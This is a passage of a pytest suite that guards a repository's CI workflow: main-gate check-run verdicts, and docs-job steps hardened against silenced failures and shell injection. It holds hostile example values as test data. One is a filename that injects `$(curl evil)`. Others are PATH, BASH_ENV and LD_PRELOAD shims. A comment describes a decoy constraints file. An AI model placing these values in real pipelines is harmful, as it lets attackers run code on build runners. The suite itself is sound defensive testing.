    payload = _gate([_gcheck(prefixed, "success")], ["pricing-artifact"])
    assert run_check("main-gate", json=payload, strict=True) == 0
    # Control: neutralise the mapping and the same run is excluded → 2.
    monkeypatch.setattr(mt, "MAIN_HEALTH_JOB_ID_TO_CONTEXT", {})
    monkeypatch.setattr(mt, "MAIN_HEALTH_CALLER", "no-such-caller")
    assert run_check("main-gate", json=payload, strict=True) == 2


def test_a_declared_pr_only_context_is_excluded_but_an_undeclared_skipped_one_is_not(capsys):
    """#15291: a required context that CANNOT report on `main` must not red the gate forever.

    `dependencies (dependency-review)` is `if: github.event_name == 'pull_request'`, so a push
    to `main` produces a `completed/skipped` check-run. While the context was ADVISORY that was
    invisible to S1; promoting it to required made `check main-gate --strict` return 2 forever —
    the "instrument that can never report green" class (measured on main `b3d19b63e4`).

    Discriminating in BOTH directions: the declared name is excluded, and an undeclared
    `skipped` is still `soft`, so this cannot become a global laundering of `skipped`. A RED for
    the declared name still returns 1, and a set of ONLY the excluded name still returns 2 — the
    non-vacuity guard is not drained by the exclusion.

    ⛔ THE TWO-GROUP ARM IS THE ONE THAT MATTERS. `(app, workflow, name)` is the grouping key, so
    one name can span several groups (a second workflow publishing it, or an unresolvable workflow
    on one attempt). The first cut of this fix keyed the exclusion on the whole-list NEWEST
    attempt, so a `skipped` in one group masked a `failure` in another and the gate returned 0
    over a red context — a false PASS. The second cut keyed it on each group's NEWEST, which still
    let a `failure` and a LATER `skipped` in the SAME group read as a skip. The grain is now every
    ATTEMPT: the context is excluded only when every attempt ever recorded for it is `skipped`.
    """
    ctx = "dependencies (dependency-review)"
    assert ctx in mt.PR_ONLY_CONTEXTS, "the declared map lost the promotion's PR-only context"
    live_main = [_gcheck("docs", "success"), _gcheck("secrets (gitleaks)", "success")]
    required = ["docs", "secrets (gitleaks)", ctx]

    # The real shape on a main push: reports, skips, and is excluded with its reason.
    assert run_check("main-gate", json=_gate([*live_main, _gcheck(ctx, "skipped")], required),
                     strict=True) == 0
    # Control: an UNLISTED skipped context is still the misconfigured-check case → 2.
    assert run_check("main-gate",
                     json=_gate([*live_main, _gcheck("mystery", "skipped")],
                                [*required[:2], "mystery"]), strict=True) == 2
    # Control: the exclusion is for `skipped` only — a RED is still a RED.
    assert run_check("main-gate", json=_gate([*live_main, _gcheck(ctx, "failure")], required),
                     strict=True) == 1
    # Control: a set of ONLY the excluded name observes no success → 2 (non-vacuity intact).
    assert run_check("main-gate", json=_gate([_gcheck(ctx, "skipped")], [ctx]), strict=True) == 2
    # ⛔ THE FALSE-PASS ARM: one group RED, a second group `skipped` with the HIGHER id, so the
    # whole-list newest is `skipped`. Before the per-group fix this returned 0 over a red context.
    split = [_gcheck(ctx, "failure", wf="wfA.yml", id=100),
             _gcheck(ctx, "skipped", wf="wfB.yml", id=300)]
    assert run_check("main-gate", json=_gate([*live_main, *split], required), strict=True) == 1
    # ... and the mirror: EVERY group skipped is a declared PR-only skip, so it IS excluded.
    both_skipped = [_gcheck(ctx, "skipped", wf="wfA.yml", id=100),
                    _gcheck(ctx, "skipped", wf="wfB.yml", id=300)]
    assert run_check("main-gate", json=_gate([*live_main, *both_skipped], required),
                     strict=True) == 0
    # ⛔ THE SAME-GROUP MASK (review cycle 6): a `failure` and a LATER `skipped` in ONE group.
    # Newest-per-group reads only the skip, so this returned 0 over a check-run that failed, and
    # 2 once the grain was `every ATTEMPT skipped` — neither told the reader a check had failed.
    # A declared name is excluded only if EVERY attempt is `skipped`; a RED attempt is a RED.
    masked = [_gcheck(ctx, "failure", id=100), _gcheck(ctx, "skipped", id=300)]
    assert run_check("main-gate", json=_gate([*live_main, *masked], required), strict=True) == 1
    # ...while a re-run that really succeeded is still a pass, so the strict reading is not a
    # blanket "any past failure blocks" — only a RED that nothing non-skipped has answered.
    rerun = [_gcheck(ctx, "failure", id=100), _gcheck(ctx, "success", id=300)]
    assert run_check("main-gate", json=_gate([*live_main, *rerun], required), strict=True) == 0
    # ⛔ AN UNCOMPLETED ATTEMPT IS NOT A RED (cycle 7). `_conclusion_token` yields the `in_flight`
    # sentinel for a non-completed run and `_token_verdict` calls anything outside its allow-lists
    # RED, so a declared name that is merely STILL RUNNING must stay UNKNOWN(2) — reporting it as
    # a failing check would be a false "main is red", the inverse of the false pass above.
    running = [{"name": ctx, "status": "in_progress", "conclusion": None,
                "details_url": "x", "app": {"slug": "g"}, "workflow": "w", "id": 100},
               _gcheck(ctx, "skipped", id=300)]
    assert run_check("main-gate", json=_gate([*live_main, *running], required), strict=True) == 2
    only_running = [{"name": ctx, "status": "in_progress", "conclusion": None,
                     "details_url": "x", "app": {"slug": "g"}, "workflow": "w", "id": 100}]
    assert run_check("main-gate", json=_gate([*live_main, *only_running], required),
                     strict=True) == 2
    # ...but a COMPLETED run with a null conclusion IS a red under this module's polarity, even
    # with a newer `skipped` beside it — the `None` sentinel that a `next(..., None)` would use
    # cannot tell "no red attempt" from "a red that reported null", and demoting the second to
    # `soft` is the wrong answer (cycle 7).
    nulled = [_gcheck(ctx, None, id=100), _gcheck(ctx, "skipped", id=300)]
    assert run_check("main-gate", json=_gate([*live_main, *nulled], required), strict=True) == 1
    # ...and the MESSAGE must name the conclusion that failed, never the newest attempt's token.
    # It printed `=skipped` inside the sentence "has a failing check" for exactly this payload, so
    # the exit code was right while the stated cause was the opposite of the verdict (#15480
    # cycle 7). Nothing pinned the sentence before this arm.
    # ⛔ DRAIN FIRST (cycle 8): `capsys.readouterr()` returns everything printed SINCE THE LAST
    # READ, and the arms above already print `...={ctx}=failure` under the CORRECT code — so
    # without this drain the assertion below passed even with the newest-token bug restored
    # (measured by reinstating `hard.append(f"{name}={token}")`: the suite still went green).
    # An arm that cannot fail is worse than no arm: it reads as coverage.
    capsys.readouterr()
    masked_rc = run_check("main-gate", json=_gate([*live_main, *masked], required), strict=True)
    masked_out = capsys.readouterr().out
    assert masked_rc == 1
    assert masked_out.strip() == f"1: required gate has a failing check: {ctx}=failure", masked_out


def test_ci_yml_declares_the_main_health_workflow_call_input():
    on = _on_block(_load_workflow("ci.yml"))
    assert "pull_request" in on, "the PR trigger must remain"
    call = on.get("workflow_call")
    assert isinstance(call, dict), "ci.yml must be callable (Task 8)"
    spec = call.get("inputs", {}).get("main_health")
    assert isinstance(spec, dict)
    assert spec.get("type") == "boolean"
    assert spec.get("default") is False


def test_the_five_required_jobs_always_run_and_are_not_name_shadowed():
    jobs = _load_workflow("ci.yml")["jobs"]
    for ctx in FIVE_MAIN_HEALTH_CONTEXTS:
        job = jobs.get(ctx)
        assert job is not None, f"{ctx} is not a job in ci.yml"
        # A required job that is `needs:`/`if:`-gated can be SKIPPED, and a
        # skipped required job reports SUCCESS (#2055) — a green signal that
        # never ran. The main-health call relies on these always running.
        assert "needs" not in job, f"{ctx} must not be needs-gated"
        # ⛔ #15408's fork guard is the ONE accepted `if:`: it skips FORK PRs only, so a member
        # PR — the path this pin protects — still always runs. Any OTHER gate is the #2055
        # defect. Asked of the JOB: a falsy `if:` (`false`, null, empty) SKIPS it, and the
        # stripper maps every falsy value to `""`.
        assert not gates_a_mergeable_pr(job), (
            f"{ctx} must not be if-gated (the only accepted `if:` is #15408's fork-PR guard)"
        )
        # A `name:` changes the emitted check-run name away from the required
        # context (emitter-map rule: `name` wins over job id).
        assert job.get("name") in (None, ctx), (
            f"{ctx} carries name={job.get('name')!r}; the check-run would not "
            f"be named {ctx!r}"
        )


def test_changes_job_honours_main_health():
    changes = _load_workflow("ci.yml")["jobs"]["changes"]
    step = next(s for s in changes["steps"] if s.get("id") == "gate")
    run = step["run"]
    # The main_health inputs are bound in the step's `env`, not written into the
    # `run:` body: GitHub compiles a `run:` containing `${{ }}` under a 21000-byte
    # cap, and this scalar crossed it (20944 raw + 66 expression bytes = 21010),
    # so GitHub refused to LOAD the workflow and it ran zero jobs — no required
    # `docs`/`legal-e2e`/`license-surface`/`pricing-artifact`/`test-isolation`
    # context could be produced (#8734). The two assertions below are the pair:
    # the binding that makes the short-circuit work, and the invariant that keeps
    # the scalar uncompiled.
    assert (step.get("env") or {}).get("MAIN_HEALTH") == "${{ inputs.main_health }}", (
        "changes must short-circuit main_health"
    )
    assert "${{" not in run, (
        "keep expression spans OUT of this `run:` — GitHub compiles it under the "
        "21000-byte cap and refuses to load the workflow (zero jobs). Bind any "
        "context value in `env:` and read the shell variable."
    )
    assert '"$MAIN_HEALTH" = "true"' in run, "the short-circuit must test the bound value"
    assert "exit 0" in run


def test_docs_job_main_health_uses_a_safe_post_merge_gate():
    steps = _load_workflow("ci.yml")["jobs"]["docs"]["steps"]
    checkouts = [
        s for s in steps if str(s.get("uses", "")).startswith("actions/checkout")
    ]
    assert any(s.get("with", {}).get("fetch-depth") == 0 for s in checkouts), (
        "the main_health checkout must set fetch-depth: 0"
    )
    # The PR path must be inert under main_health (there is no PR base on a
    # schedule, and #2386's fail-closed check would otherwise red the nightly).
    changed = next(s for s in steps if s.get("id") == "changed")
    assert "main_health" in changed.get("if", "")
    mh = next(s for s in steps if s.get("id") == "changed_mh")
    assert "main_health" in mh.get("if", "")
    assert "HEAD^" in mh["run"]
    # A deleted/renamed-away .md path does not exist on disk and lychee
    # hard-errors on a nonexistent input — the list must be AC(M)R only.
    assert "--diff-filter" in mh["run"] and "ACMR" in mh["run"]
    # Filenames are PR-author-controlled: they must never be interpolated into a
    # shell command (#4449). markdownlint consumes them as ARGV; lychee reads a
    # FILE — neither via `${{ ... }}` text expansion.
    lint = next(
        s for s in steps if str(s.get("name", "")).startswith("Markdownlint (main health")
    )
    # #10265: the NUL-delimited ARGV transport moved into the producer we own —
    # the same MOVE `tests/test_docs_lint_baseline.py` took for the capture pin,
    # not a relaxation. The step now names a FILE and the producer feeds it to the
    # linter NUL-delimited; `xargs -0` in THIS `run:` would only match the comments
    # that still say so.
    _assert_markdownlint_consumes_the_list_as_nul_argv(lint["run"], "changed-md.nul")
    assert "${{ steps.changed_mh" not in lint["run"]
    link = next(
        s for s in steps if str(s.get("name", "")).startswith("Link check (main health")
    )
    # #9708: the link consumer is a `run:` step invoking the producer we own, so
    # the file-list contract is pinned on its ARGV instead of on the composite
    # action's `args:` (which also carried the action's silent-empty failure).
    assert '--files-from "$RUNNER_TEMP/changed-md.txt"' in link["run"]
    assert "${{ steps.changed_mh" not in link["run"]
    # A link-free markdown file is legitimate: the producer treats lychee's
    # `total: 0` as a verdict, and only an ABSENT report as a failure.
    assert ".github/scripts/docs-link-check.sh" in link["run"]


def test_docs_job_guards_tracked_generated_artifacts_on_every_pr():
    """#4454: a docs-only PR never runs the matrix, so a TRACKED generated
    artifact was unguarded from the one direction that can stale it.

    ``docs/`` and ``tools/`` are in NON_PYTHON_PREFIXES, so editing only
    ``docs/product/bridge-table.md`` selects ``surfaces: []`` and
    ``tests/test_bridge_table.py`` never runs. PR #4177 closed the generator-only
    direction; the generated OUTPUT was left open.

    The step must live in the ``docs`` job specifically. That job is a REQUIRED
    context and carries no ``paths:`` filter, so it is the one place the check
    cannot inherit the very skip it is closing. A path-gated home would reproduce
    the #2802 shape, where a repo-wide gate was invisible to every gate and
    shipped to main twice.
    """
    workflow = _load_workflow("ci.yml")
    # Preconditions, read from the RECORDED source rather than a literal in this
    # file: if the host job stops being required, or gains a paths: filter, the
    # step below silently stops blocking anything. Asserting membership of a
    # constant defined a few lines up would be self-satisfying and would say
    # nothing about branch protection.
    recorded = _json.loads(
        (ROOT / "docs" / "ci" / "required-contexts.json").read_text()
    )
    assert "docs" in recorded["required_contexts"], (
        "the docs job must be a REQUIRED context for this gate to block a merge"
    )
    # The trigger must be PRESENT and UNFILTERED. `.get("pull_request")` returns
    # None both for `pull_request: {}` (the real config) and for the trigger
    # being absent entirely, so `is None or "paths" not in ...` passes when the
    # workflow has no PR trigger at all — pinning nothing (found in review).
    on_block = _on_block(workflow)
    assert "pull_request" in on_block, (
        "ci.yml must retain a pull_request trigger, or the docs job reports "
        "nothing and this required context blocks every merge"
    )
    assert not (on_block["pull_request"] or {}).get("paths"), (
        "the docs job must run on EVERY pull_request, or this check inherits "
        "the docs-PR skip it exists to close"
    )
    steps = workflow["jobs"]["docs"]["steps"]

    def _code(spec: dict) -> str:
        # Comments are not invocations: a `#`-prefixed command still contains the
        # substring, so a bare substring assertion passes on a COMMENTED-OUT
        # check and the pin reports a guard that does not run. Same intent as
        # `_code` in tests/test_ci_selection.py.
        return "\n".join(
            line
            for line in (spec.get("run") or "").splitlines()
            if not line.strip().startswith("#")
        )

    step = next(
        s for s in steps
        if str(s.get("name", "")).startswith("Generated-artifact drift check")
    )
    code = _code(step)
    # EXACTLY ONE step may carry the invocations. A `next(...)` lookup happily
    # accepts a decoy step with the right name while the real one is disabled.
    matching = [s for s in steps if "tools/bridge_table.py --check" in _code(s)]
    assert len(matching) == 1, (
        f"exactly one step may run the drift checks; found {len(matching)} — a "
        "second step carrying the same command can hide a disabled real step, "
        "and a bare `next(...)` lookup would accept the decoy"
    )
    # THE INVOCATION IS EXACT, not a membership test. This is the sibling idiom
    # already enforced for the other required gates (tests/test_ci_selection.py
    # asserts `run.strip() == expected`): a trailing `|| true`, `; true`,
    # `2>/dev/null || :`, `| true`, `&`, a `set +e` wrapper, or an `echo`
    # containing the command all satisfy a MEMBERSHIP test while making a REAL
    # failure report green — the #2656/#5373 silencing idiom, and the exact class
    # this PR exists to close. Measured before this assertion: `|| true` and
    # `echo "...--check"` both left BOTH pins GREEN. Filtering comments first
    # (above) means exactness also rules out a commented-out command.
    # ONE list, shared with `tests/test_mcp_rename_table.py` (#11412 root 2): the
    # copies were hand-typed and byte-identical, so an added invocation reded BOTH
    # shards on every PR at once. The list, its order and the reason each command
    # is there live in `tests/_docs_drift_step.py` — including the map guard's TWO
    # arms, which `#11084` extended the step with.
    #
    # The count is deliberately NOT in this message: saying "the five verify-only
    # commands" is the drift that made the duplicated copies stale, because an
    # invocation added later does not necessarily carry a `--check` flag.
    expected = EXPECTED_DOCS_DRIFT_STEP
    assert code.strip() == expected, (
        "the drift step must invoke EXACTLY the commands in "
        "`tests/_docs_drift_step.py`, in that order — no shell operator, no "
        "wrapper, no trailing anything, or a real failure reports green "
        f"(#2656); got {code!r}"
    )
    # The step may carry only the keys that cannot silence it. Enumerating the
    # silencing keys one at a time is what left the next one open, so the rule is
    # an ALLOW-list instead: `if:`/`continue-on-error:` skip a real failure,
    # `shell:` swallows its exit code, `working-directory:` can point at a stub
    # `tools/` tree, and `env:` (a PATH shim) shadows `python3` so the real
    # `--check` never runs. `id:` and `timeout-minutes:` are allowed because they
    # neither skip nor mask the step (the sibling gate at
    # tests/test_ci_selection.py:3022 is the enumerated-but-`if`-allowed form;
    # measured GREEN on the enumerated form here for a step-level
    # `env: {PATH: ...}` shim and a job-level `defaults.run.working-directory`).
    _allowed_step_keys = {"name", "run", "id", "timeout-minutes"}
    _extra_keys = sorted(set(step) - _allowed_step_keys)
    assert not _extra_keys, (
        f"the drift step may carry only {sorted(_allowed_step_keys)}; found "
        f"{_extra_keys}. Any other Actions step key is a silencing vector (#2656)"
    )
    docs_job = workflow["jobs"]["docs"]
    # The scope-level knobs (`defaults.run`, `if:`, `env:`, `container:`) on the workflow and on the
    # `docs` job are ONE policy shared with `tests/test_mcp_rename_table.py`, so it lives in
    # `tests/_docs_drift_step.py` beside `EXPECTED_DOCS_DRIFT_STEP` for the same #11412 reason: a
    # policy stated twice reds two shards on the next correct edit.
    _scope_violations = gate_scope_violations(workflow, docs_job)
    assert not _scope_violations, "\n".join(_scope_violations)
    # A sibling step can install the shim without touching the drift step:
    # appending a directory holding an `exit 0` stub named `python3` to
    # `$GITHUB_PATH` leaves the drift step's own shape pristine. This scan reds
    # on that edit, and on any sibling `$GITHUB_PATH`/`$GITHUB_ENV` write. It
    # does not detect an obfuscated token build, a stub interpreter written to
    # /usr/local/bin, or a generator overwritten under `tools/` — measured GREEN.
    _shim_writers = sorted(
        str(s.get("name") or s.get("uses") or "<unnamed>")
        for s in docs_job.get("steps") or []
        if s is not step
        and (
            "GITHUB_PATH" in _code(s) or "GITHUB_ENV" in _code(s)
        )
    )
    assert not _shim_writers, (
        f"a sibling step writes `$GITHUB_PATH`/`$GITHUB_ENV` (found: "
        f"{_shim_writers}) — appending a shim directory makes `python3` resolve "
        "to a stub that exits 0, leaving the drift step's own shape clean (#2656)"
    )
    # A job-level `continue-on-error` silences the whole job (and so the required
    # context); `needs:` is subtler and worse — an upstream failure SKIPS the job
    # rather than failing it, so the guard never runs and the required context is
    # never reported (#2656).
    assert not workflow["jobs"]["docs"].get("continue-on-error"), (
        "a job-level continue-on-error on `docs` would let a failing drift check "
        "report success (#2656)"
    )
    _needs = workflow["jobs"]["docs"].get("needs") or []
    assert not (_needs if isinstance(_needs, list) else [_needs]), (
        "the `docs` job must have no `needs:` — an upstream failure would SKIP "
        "the guard instead of failing it (#2656)"
    )
    # The generators import `tortoise.sdk`, which pulls the full declared
    # dependency set (numpy, prometheus_client, fastmcp). Without the package
    # install both commands abort at IMPORT time and the step exits 1 on EVERY
    # PR — a fail-always gate that reds this required context and blocks all
    # merges. Installing only the obvious `pyyaml` is the mistake this pins.
    assert "pip install -e ." in code, (
        "the step must install the package; the generators import tortoise.sdk "
        "and abort on missing runtime deps otherwise"
    )
    # `--check` verifies and exits non-zero on drift. A bare invocation would
    # REWRITE the artifact and always pass — the check would look present and
    # never fire, which is worse than absent. Exactness above already forces the
    # `--check` form, so these are the artifact-identity assertions.
    #
    # Every LISTED artifact is a TRACKED generated file whose `--check` re-renders
    # and exits non-zero on drift. Verified against a positive control per tool:
    # injecting a line into the artifact it owns makes that tool exit 1, and
    # `sdk_surface.py` additionally owns the tracked `config/sdk-surface.json`.
    for tool in ("bridge_table", "mcp_rename_table", "sdk_surface"):
        assert f"tools/{tool}.py --check" in code, (
            f"{tool} writes a TRACKED generated artifact and must be verified"
        )
    # Both generators carry the #5128 >=3.12 runtime guard, so the step must
    # bring its own interpreter rather than inherit the runner default — on an
    # older default the guard exits EXIT_USAGE and reds the job for a reason
    # that has nothing to do with the artifact.
    setup = next(
        s for s in steps if str(s.get("uses", "")).startswith("actions/setup-python")
    )
    assert setup["with"]["python-version"] == "3.12"
    # Negative control: `sdk_rename_table.py --check` is deliberately NOT listed.
    # Its output `docs/product/sdk-rename-table.md` is untracked (.gitignore:112), so
    # in a clean checkout a bare `--check` has no file to compare and exits 1 on
    # EVERY run — a fail-always gate, not a drift gate (measured: with that output
    # absent, the command exits 1). Its tracked-input validation is reachable only
    # via `--out` to a rendered copy, which `tests/test_sdk_rename_table.py` does.
    assert "sdk_rename_table" not in code


def test_the_workflow_env_allowance_admits_exactly_the_pinned_pair():
    """#15284: the `ci.yml` `env:` allowance is a GATE, not a hole in one.

    The guard above used to refuse any workflow-scope `env:` outright, which was right while nothing
    needed one. `PIP_CONSTRAINT` now does (this job's drift step opens with `pip install -e .`), so
    the refusal became an allow-list plus a pinned VALUE — and the teeth are what this test proves:
    a second key, and the admitted key carrying any other value, must both stay violations.
    """
    pinned = "${{ github.workspace }}/.github/pip-constraints.txt"
    assert {"PIP_CONSTRAINT": pinned} == GATE_ENV_ALLOWANCE, (
        "the ci.yml allowance is one pinned pair; widening it is a deliberate edit here, not a "
        "silent one (#2656, #15284)"
    )
    # The real workflow is admitted (no violation), so the guard above is not passing vacuously.
    assert not gate_env_violations(
        {"env": {"PIP_CONSTRAINT": pinned}}, "ci.yml", GATE_ENV_ALLOWANCE
    ), "the pinned pair must be admitted, or the guard refuses the tree it is meant to allow"
    # A key beside it — any key — is a shim vector: `PATH` to shadow `python3`, `BASH_ENV`/
    # `PYTHONPATH`/`LD_PRELOAD` to hook it without touching `PATH`.
    for smuggled in ({"PATH": "/tmp/stub"}, {"BASH_ENV": "/tmp/hook.sh"},
                     {"PYTHONPATH": "/tmp"}, {"LD_PRELOAD": "/tmp/x.so"}):
        env = {"PIP_CONSTRAINT": pinned, **smuggled}
        assert gate_env_violations({"env": env}, "ci.yml", GATE_ENV_ALLOWANCE), (
            f"`{next(iter(smuggled))}` beside the pinned key must be refused — every key above the "
            "drift step can hook its interpreter without touching `PATH` (#2656)"
        )
    # The admitted key with a free value is the SAME lever one step removed: pip honours index
    # options inside a constraints file, so a decoy file can pull a wheel that runs at startup.
    assert gate_env_violations(
        {"env": {"PIP_CONSTRAINT": "/tmp/decoy.txt"}}, "ci.yml", GATE_ENV_ALLOWANCE
    ), "`PIP_CONSTRAINT` with any other value must be refused (#15284)"
    # A scope that may carry none (the docs job) refuses even the pair, so the allowance cannot be
    # moved one scope down without a deliberate edit.
    assert gate_env_violations(
        {"env": {"PIP_CONSTRAINT": pinned}}, "the docs job", {}
    ), "a scope passed an empty allowance must refuse the pinned pair too"
    # …and that empty allowance is what `gate_scope_violations` actually PASSES for the docs job.
    # Without this the wiring could be reversed (`(docs_job, "the docs job", GATE_ENV_ALLOWANCE)`)
    # with every arm above still green, because they exercise the function, not the call.
    assert gate_scope_violations({}, {"env": {"PIP_CONSTRAINT": pinned}}), (
        "`gate_scope_violations` must hand the docs job an EMPTY allowance — with the workflow-scope "
        "allowance it would silently admit a job-level copy of the pin (#15284)"
    )


#: The four scope-level knobs `gate_scope_violations` refuses, covered by FIVE mutants: `defaults.run`
#: contributes two keys (`shell`, `working-directory`), and `if`/`env`/`container` one each. The
#: `defaults.run` keys swallow the exit code or relocate the step (`if`/`container` are whole-job
#: mutations), so every one is proven against a real `docs` job rather than read off the code.
_SCOPE_MUTANTS = (
    ("defaults", {"defaults": {"run": {"shell": "bash -x"}}}, "defaults.run.shell"),
    ("defaults", {"defaults": {"run": {"working-directory": "/tmp/stub"}}},
     "defaults.run.working-directory"),
    ("if", {"if": "false"}, "if"),
    ("env", {"env": {"PATH": "/tmp/stub"}}, "env"),
    ("container", {"container": "debian:12"}, "container"),
)


def test_the_scope_policy_refuses_every_knob_it_names():
    """#2656: the SHARED scope policy is a gate — each knob it names actually reds.

    `gate_scope_violations` replaced a block that was written out twice, so a mutation arm here
    covers both guards. Each mutant is applied to the real `docs` job from `ci.yml`, one knob at a
    time, and the unmutated job must stay clean — otherwise the arms would pass vacuously.
    """
    workflow = _load_workflow("ci.yml")
    docs_job = workflow["jobs"]["docs"]
    assert not gate_scope_violations(workflow, docs_job), (
        "the real ci.yml must satisfy the scope policy: "
        f"{gate_scope_violations(workflow, docs_job)}"
    )
    for knob, mutation, named in _SCOPE_MUTANTS:
        mutated = {**docs_job, **mutation}
        found = gate_scope_violations(workflow, mutated)
        assert found, f"a `{knob}` on the docs job must be refused (#2656)"
        assert any(named in violation for violation in found), (
            f"the `{knob}` mutant must be named in its violation, so a red points at the knob; "
            f"got {found}"
        )


def test_the_allowance_value_is_the_spelling_the_pip_gate_accepts():
    """#15284: the docs guard's pinned value is the spelling the pip gate's OWNER accepts.

    `.github/scripts/pip-constraints-check.py` decides the one accepted spelling and refuses a
    workflow that stops exporting the file. The same value is stated in two places by necessity
    (that gate and `tests/_docs_drift_step.py` — the third, the capstone pin for `python-ci.yml`,
    went with the CI-shape pin this repo deleted), so a change
    to the spelling has to move both — and this arm makes the coupling mechanical: the gate's
    own `_accepted_value()` is fed this constant, so a spelling this guard pins but the gate would
    refuse reds HERE, at the guard that would have false-blocked the tree.
    """
    import importlib.util  # local: this module's stdlib-only import set is deliberate

    gate_path = ROOT / ".github/scripts/pip-constraints-check.py"
    spec = importlib.util.spec_from_file_location("_pip_constraints_gate_for_docs_pin", gate_path)
    assert spec and spec.loader, f"cannot load the pip gate at {gate_path}"
    gate = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(gate)
    value = GATE_ENV_ALLOWANCE["PIP_CONSTRAINT"]
    assert gate._accepted_value(value), (
        f"the docs guard pins {value!r}, which `.github/scripts/pip-constraints-check.py` does not "
        "accept (`_EXPORT_PREFIXES` + `_accepted_value`, exact match) — the guard would "
        "false-block a tree the pip gate passes (#15284)"
    )
    # Negative control: the gate's acceptance is what discriminates, not a tautology — a bare
    # relative path is the spelling the gate's own comment records as REJECTED.
    assert not gate._accepted_value(".github/pip-constraints.txt"), (
        "the bare relative path must be refused by the gate, or the positive arm above proves "
        "nothing (#15284 review round 3)"
    )


def test_docs_job_pr_path_never_interpolates_filenames():
    """#4449: the PR path's changed-markdown list is DATA, never shell text.

    The main-health path was fixed and pinned by
    ``test_docs_job_main_health_uses_a_safe_post_merge_gate``. The PR path kept
    ``${{ steps.changed.outputs.files }}`` interpolated into a ``run:`` AND into
    lychee's ``args:``, and it stayed unreachable only because the PR checkout
    was SHALLOW: with no ``github.event.pull_request.base.sha`` in the object
    store the ``git diff`` failed, ``|| true`` swallowed it, the list came out
    empty, and both consuming steps were skipped. That is an accident of the
    checkout depth, not a control (#4449). Deepen the checkout and a list of
    PR-AUTHOR-CONTROLLED filenames reaches a shell, where a path like
    ``x $(curl evil)/a.md`` executes on the runner — including on a fork PR.

    Both arms are pinned: the list is produced NUL-delimited into a FILE, and
    each consumer reads that file (``xargs -0`` / ``--files-from``) instead of
    receiving interpolated text.
    """
    steps = _load_workflow("ci.yml")["jobs"]["docs"]["steps"]

    changed = next(s for s in steps if s.get("id") == "changed")
    run = changed["run"]

    def _logical(startswith: str) -> str:
        """The shell logical line beginning with ``startswith``, comments stripped.

        Assertions must target a SPECIFIC command: matching the whole ``run``
        block lets an UNRELATED occurrence satisfy them, which is not a pin.
        Measured on an earlier revision of this test — a bare ``"-z" in run``
        was satisfied by the ``sed -z`` two lines later, and a bare
        ``"|| true" in run`` by the ``grep -c . ... || true`` in the count
        line, so deleting ``-z`` or the tolerance from the ``git diff`` left
        the whole suite green. Command continuations (``\\``) are joined.
        """
        code = [ln for ln in run.splitlines() if not ln.lstrip().startswith("#")]
        for i, ln in enumerate(code):
            if ln.strip().startswith(startswith):
                parts, j = [], i
                while j < len(code):
                    parts.append(code[j].strip())
                    if not code[j].rstrip().endswith("\\"):
                        break
                    j += 1
                return " ".join(parts)
        raise AssertionError(f"no shell command beginning {startswith!r} in run block")

    diff_cmd = _logical("git diff")
    # NUL-delimited output on the DIFF ITSELF (not the `sed -z` below it).
    assert "-z" in diff_cmd, diff_cmd
    assert "--name-only" in diff_cmd, diff_cmd
    # Only paths that exist on disk: lychee hard-errors on a nonexistent input,
    # and under `--no-renames` a rename contributes its deleted source path.
    assert "--diff-filter ACMR" in diff_cmd, diff_cmd
    # #2386/#5476: the diff must NOT tolerate a failure. The tolerance existed
    # because the PR checkout was shallow (no base sha), so git exited 128 and
    # `bash -e` would have aborted the step — and it turned that failure into an
    # EMPTY list and a REQUIRED check that reported success having linted
    # nothing. The PR checkout is now full-depth (fetch-depth: 0, asserted
    # below), so the base resolves; a tolerance here would restore the silent
    # green. Fail closed instead.
    assert not ("|| :" in diff_cmd or diff_cmd.rstrip().endswith("|| true")), (
        f"the PR diff must not swallow a failure (#2386): {diff_cmd!r}"
    )
    pr_checkout = next(
        s for s in steps if str(s.get("uses", "")).startswith("actions/checkout")
    )
    assert pr_checkout.get("with", {}).get("fetch-depth") == 0, (
        "the PR checkout must be full-depth, or pull_request.base.sha is absent "
        "and the fail-closed diff above cannot resolve (#2386)"
    )
    assert "$RUNNER_TEMP/pr-md.raw.nul" in diff_cmd, diff_cmd

    # The list is never published as step-output TEXT (a later `${{ ... }}`
    # would re-parse the filenames as shell).
    assert 'echo "files=' not in run, (
        "the PR path must not publish the filenames as step OUTPUT text: a "
        "later `${{ steps.changed.outputs.files }}` re-parses them as shell"
    )
    count_cmd = _logical("count=")
    assert "pr-md.txt" in count_cmd, count_cmd

    lint = next(
        s for s in steps if str(s.get("name", "")) == "Markdownlint (changed files)"
    )
    _assert_markdownlint_consumes_the_list_as_nul_argv(lint["run"], "pr-md.nul")
    # PROBE (non-vacuity): the producer half must RED on both shapes that look
    # like the transport and are not it — a space-split (`xargs "$BIN"`, which
    # tears any filename containing a space or newline into two arguments) and a
    # command line the list is never read off (`xargs -0` with no `<`). Without
    # this the widened pin would be satisfied by the WORD `xargs` alone.
    _producer_ok = (
        'bash .github/scripts/docs-markdownlint.sh \\\n'
        '  --files-from "$RUNNER_TEMP/pr-md.nul"\n'
    )
    for broken, why in (
        ('xargs "$BIN" <"$FILES_FROM"\n', "consumed NUL-delimited"),
        ('xargs -0 "$BIN" >"$TMP_REPORT" 2>&1\n', "must arrive on STDIN"),
    ):
        with pytest.raises(AssertionError, match=why):
            _assert_markdownlint_consumes_the_list_as_nul_argv(
                _producer_ok, "pr-md.nul", producer_text=broken
            )
    # … and the FINDER: a leftover comment mentioning `xargs -0` must not satisfy
    # it. That is the pre-#10265 shape this pin replaced — the transport gone from
    # the body while its description survived in the comments.
    with pytest.raises(AssertionError, match="no xargs invocation"):
        _markdownlint_argv_consumer(
            "# NUL-delimited ARGV via xargs -0 — a filename is data (#4449).\n"
            "xargs_helper() { :; }\n"
        )
    assert "steps.changed.outputs.files" not in lint["run"]
    assert "${{ steps.changed" not in lint["run"]

    link = next(
        s for s in steps if str(s.get("name", "")) == "Link check (changed files)"
    )
    # #9708: after the composite action was replaced by a `run:` step we own, the
    # "the list is DATA" contract is pinned on the producer's ARGV. It is the same
    # contract — `--files-from` still reads a FILE — but the step that can now
    # swallow it (and did: an empty report on a missing binary) is ours.
    assert '--files-from "$RUNNER_TEMP/pr-md.txt"' in link["run"], (
        "lychee must read the list from a FILE"
    )
    assert "steps.changed.outputs.files" not in link["run"]
    assert "${{ steps.changed" not in link["run"]

    # Both consumers must ALSO be guarded on the PR path: the main-health path
    # sets no `changed` output, so an unguarded `count != '0'` would be TRUE on
    # an empty count and run the step on the nightly with no list.
    for step in (lint, link):
        cond = str(step.get("if", ""))
        assert "!inputs.main_health" in cond, (
            f"{step.get('name')!r} must stay on the PR path only"
        )
        assert "count" in cond, (
